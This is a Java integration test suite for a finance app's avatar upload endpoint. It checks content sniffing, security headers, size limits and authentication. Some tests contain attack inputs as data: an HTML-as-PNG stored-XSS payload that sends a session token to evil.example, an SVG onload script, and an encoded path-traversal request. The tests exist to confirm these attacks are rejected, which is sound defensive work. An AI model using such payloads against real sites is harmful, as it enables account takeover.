package com.financetracker.identity.avatar;

import static org.assertj.core.api.Assertions.assertThat;

import com.financetracker.identity.support.IntegrationTestBase;
import com.financetracker.identity.support.TestApi.Response;
import java.nio.charset.StandardCharsets;
import java.util.Arrays;
import org.junit.jupiter.api.Test;
import org.springframework.core.io.ByteArrayResource;
import org.springframework.http.HttpEntity;
import org.springframework.http.HttpHeaders;
import org.springframework.http.MediaType;
import org.springframework.util.LinkedMultiValueMap;
import org.springframework.util.MultiValueMap;

class AvatarIntegrationTest extends IntegrationTestBase {

    static final byte[] PNG = withPrefix(new byte[] {(byte) 0x89, 'P', 'N', 'G', '\r', '\n', 0x1A, '\n'}, 200);

    @Test
    void uploadedImageIsServedWithSafeHeaders() {
        LoggedIn session = registerAndLogin();

        Response upload = upload(session.accessToken(), PNG, "me.png", MediaType.IMAGE_PNG);

        assertThat(upload.status()).isEqualTo(200);
        String url = upload.field("avatarUrl");
        assertThat(url).matches("/api/avatars/[a-f0-9]{32}\\.png");

        Response image = api.get(url).send();
        assertThat(image.status()).isEqualTo(200);
        assertThat(image.bytes()).isEqualTo(PNG);
        assertThat(image.headers().getContentType()).isEqualTo(MediaType.IMAGE_PNG);
        assertThat(image.headers().getFirst("X-Content-Type-Options")).isEqualTo("nosniff");
        assertThat(image.headers().getFirst("Content-Security-Policy")).isEqualTo("default-src 'none'; sandbox");
        assertThat(api.get("/api/users/me").bearer(session.accessToken()).send().field("avatarUrl")).isEqualTo(url);
    }

    @Test
    void htmlDisguisedAsPngIsRejected() {
        // Regression for old bug #6: the extension was trusted, so this became stored XSS.
        LoggedIn session = registerAndLogin();
        byte[] html = "<html><script>fetch('https://evil.example/?t='+sessionStorage.token)</script></html>"
                .getBytes(StandardCharsets.UTF_8);

        Response response = upload(session.accessToken(), html, "cat.png", MediaType.IMAGE_PNG);

        assertThat(response.status()).isEqualTo(415);
        assertThat(response.field("code")).isEqualTo("unsupported_image");
    }

    @Test
    void svgIsRejected() {
        LoggedIn session = registerAndLogin();
        byte[] svg = "<svg xmlns=\"http://www.w3.org/2000/svg\" onload=\"alert(1)\"/>".getBytes(StandardCharsets.UTF_8);

        assertThat(upload(session.accessToken(), svg, "logo.svg", MediaType.valueOf("image/svg+xml")).status())
                .isEqualTo(415);
    }

    @Test
    void filesOver2MbAreRejected() {
        LoggedIn session = registerAndLogin();
        byte[] big = withPrefix(PNG, 2 * 1024 * 1024 + 512 * 1024);

        assertThat(upload(session.accessToken(), big, "big.png", MediaType.IMAGE_PNG).status()).isEqualTo(413);
    }

    @Test
    void replacingOrRemovingDeletesTheOldFile() {
        LoggedIn session = registerAndLogin();
        String first = upload(session.accessToken(), PNG, "a.png", MediaType.IMAGE_PNG).field("avatarUrl");
        String second = upload(session.accessToken(), PNG, "b.png", MediaType.IMAGE_PNG).field("avatarUrl");

        assertThat(second).isNotEqualTo(first);
        assertThat(api.get(first).send().status()).isEqualTo(404);

        Response removed = api.delete("/api/users/me/avatar").bearer(session.accessToken()).send();
        assertThat(removed.status()).isEqualTo(204);
        assertThat(api.get(second).send().status()).isEqualTo(404);
        assertThat(api.get("/api/users/me").bearer(session.accessToken()).send().json().path("avatarUrl").isNull())
                .isTrue();
    }

    @Test
    void invalidKeysAreNotFound() {
        assertThat(api.get("/api/avatars/not-a-key.png").send().status()).isEqualTo(404);
        assertThat(api.get("/api/avatars/0123456789abcdef0123456789abcdef.html").send().status()).isEqualTo(404);
        assertThat(api.get("/api/avatars/%2e%2e%2f%2e%2e%2fbuild.gradle").send().status()).isBetween(400, 404);
    }

    @Test
    void uploadNeedsAToken() {
        assertThat(upload(null, PNG, "me.png", MediaType.IMAGE_PNG).status()).isEqualTo(401);
    }

    private Response upload(String accessToken, byte[] content, String filename, MediaType declaredType) {
        ByteArrayResource resource = new ByteArrayResource(content) {
            @Override
            public String getFilename() {
                return filename;
            }
        };
        HttpHeaders partHeaders = new HttpHeaders();
        partHeaders.setContentType(declaredType); // whatever the client claims; the server ignores it
        MultiValueMap<String, Object> parts = new LinkedMultiValueMap<>();
        parts.add("file", new HttpEntity<>(resource, partHeaders));
        var request = api.put("/api/users/me/avatar").multipart(parts);
        if (accessToken != null) {
            request.bearer(accessToken);
        }
        return request.send();
    }

    private static byte[] withPrefix(byte[] prefix, int length) {
        byte[] bytes = Arrays.copyOf(prefix, length);
        for (int i = prefix.length; i < length; i++) {
            bytes[i] = (byte) (i % 251);
        }
        return bytes;
    }
}
